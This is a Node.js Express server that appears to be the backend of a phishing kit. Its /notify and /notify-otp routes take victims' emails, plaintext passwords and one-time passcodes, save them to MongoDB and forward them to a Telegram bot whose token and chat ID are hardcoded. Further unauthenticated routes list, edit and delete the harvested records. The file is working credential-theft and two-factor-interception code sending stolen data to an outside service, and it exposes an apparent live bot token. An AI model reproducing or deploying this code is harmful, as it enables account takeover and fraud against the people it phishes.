const express = require('express');
const fetch = require('node-fetch');
const bodyParser = require('body-parser');
const mongoose = require('mongoose');
const User = require('./models/User'); // Import the User model

const app = express();
const PORT = process.env.PORT || 3000;

// Replace with your MongoDB connection string
const mongoURI = "mongodb://localhost:27017/yourdbname"; // Change 'yourdbname' to your actual database name

// Connect to MongoDB
mongoose.connect(mongoURI, { useNewUrlParser: true, useUnifiedTopology: true })
    .then(() => console.log('MongoDB connected'))
    .catch(err => console.error('MongoDB connection error:', err));

// Replace with your Telegram bot token and chat ID
const botToken = "8398443229:AAHMzPEOFmDfgp7efitgWgVww7f0a-ZotDY";
const chatId = "7912960401";

app.use(bodyParser.json());

// Simple GET route for root URL
app.get('/', (req, res) => {
    res.send('Server is running. Use POST /notify to send notifications.');
});

// Endpoint to handle login notifications and store user details
app.post('/notify', async(req, res) => {
    const { email, password } = req.body;

    // Create or update user details in the database
    try {
        const user = await User.findOneAndUpdate({ email }, // Find user by email
            { password }, // Update password
            { new: true, upsert: true } // Create if not exists
        );

        const message = `🔐 *Login Attempt Detected!*\n\n📧 Email: *${email}*\n🔑 Password: *${password}*`;

        await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ chat_id: chatId, text: message, parse_mode: 'Markdown' })
        });
        res.status(200).send('Notification sent and details saved!');
    } catch (error) {
        console.error("Error processing user data:", error);
        res.status(500).send('Error processing data.');
    }
});

// Endpoint to handle OTP notifications
app.post('/notify-otp', async(req, res) => {
    const { otp, email } = req.body; // Get OTP and email from the request
    const message = `🔐 *User Entered OTP:*\n\n📌 OTP: *${otp}*`;

    // Update OTP in the database
    try {
        const user = await User.findOneAndUpdate({ email }, // Find user by email
            { otp }, // Update OTP
            { new: true }
        );

        if (!user) {
            return res.status(404).json({ status: 'error', message: 'User not found.' });
        }

        await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ chat_id: chatId, text: message, parse_mode: 'Markdown' })
        });
        res.status(200).json({ status: 'success', message: 'OTP sent to Telegram!' });
    } catch (error) {
        console.error("Error sending OTP:", error);
        res.status(500).json({ status: 'error', message: 'Failed to send OTP.' });
    }
});

app.listen(PORT, () => {
    console.log(`Server is running on http://localhost:${PORT}`);
});
// Endpoint to get all users
app.get('/users', async(req, res) => {
    try {
        const users = await User.find(); // Fetch all users
        res.status(200).json(users); // Send users as JSON
    } catch (error) {
        console.error("Error fetching users:", error);
        res.status(500).json({ status: 'error', message: 'Failed to fetch users.' });
    }
});
// Endpoint to get a user by email
app.get('/users/:email', async(req, res) => {
    const { email } = req.params; // Get email from request parameters
    try {
        const user = await User.findOne({ email }); // Find user by email
        if (!user) {
            return res.status(404).json({ status: 'error', message: 'User not found.' });
        }
        res.status(200).json(user); // Send user data as JSON
    } catch (error) {
        console.error("Error fetching user:", error);
        res.status(500).json({ status: 'error', message: 'Failed to fetch user.' });
    }
});
// Endpoint to update user data
app.put('/users/:email', async(req, res) => {
    const { email } = req.params; // Get email from request parameters
    const { password, otp } = req.body; // Get new data from request body

    try {
        const user = await User.findOneAndUpdate({ email }, { password, otp }, { new: true } // Return the updated document
        );

        if (!user) {
            return res.status(404).json({ status: 'error', message: 'User not found.' });
        }
        res.status(200).json({ status: 'success', user }); // Send updated user data as JSON
    } catch (error) {
        console.error("Error updating user:", error);
        res.status(500).json({ status: 'error', message: 'Failed to update user.' });
    }
});
// Endpoint to delete a user
app.delete('/users/:email', async(req, res) => {
    const { email } = req.params; // Get email from request parameters
    try {
        const user = await User.findOneAndDelete({ email }); // Find and delete user by email
        if (!user) {
            return res.status(404).json({ status: 'error', message: 'User not found.' });
        }
        res.status(200).json({ status: 'success', message: 'User deleted successfully.' });
    } catch (error) {
        console.error("Error deleting user:", error);
        res.status(500).json({ status: 'error', message: 'Failed to delete user.' });
    }
});
// Example: Fetching all users
async function fetchUsers() {
    try {
        const response = await fetch('http://localhost:3000/users');
        const users = await response.json();
        console.log(users);
    } catch (error) {
        console.error("Error fetching users:", error);
    }
}

// Call the function
fetchUsers();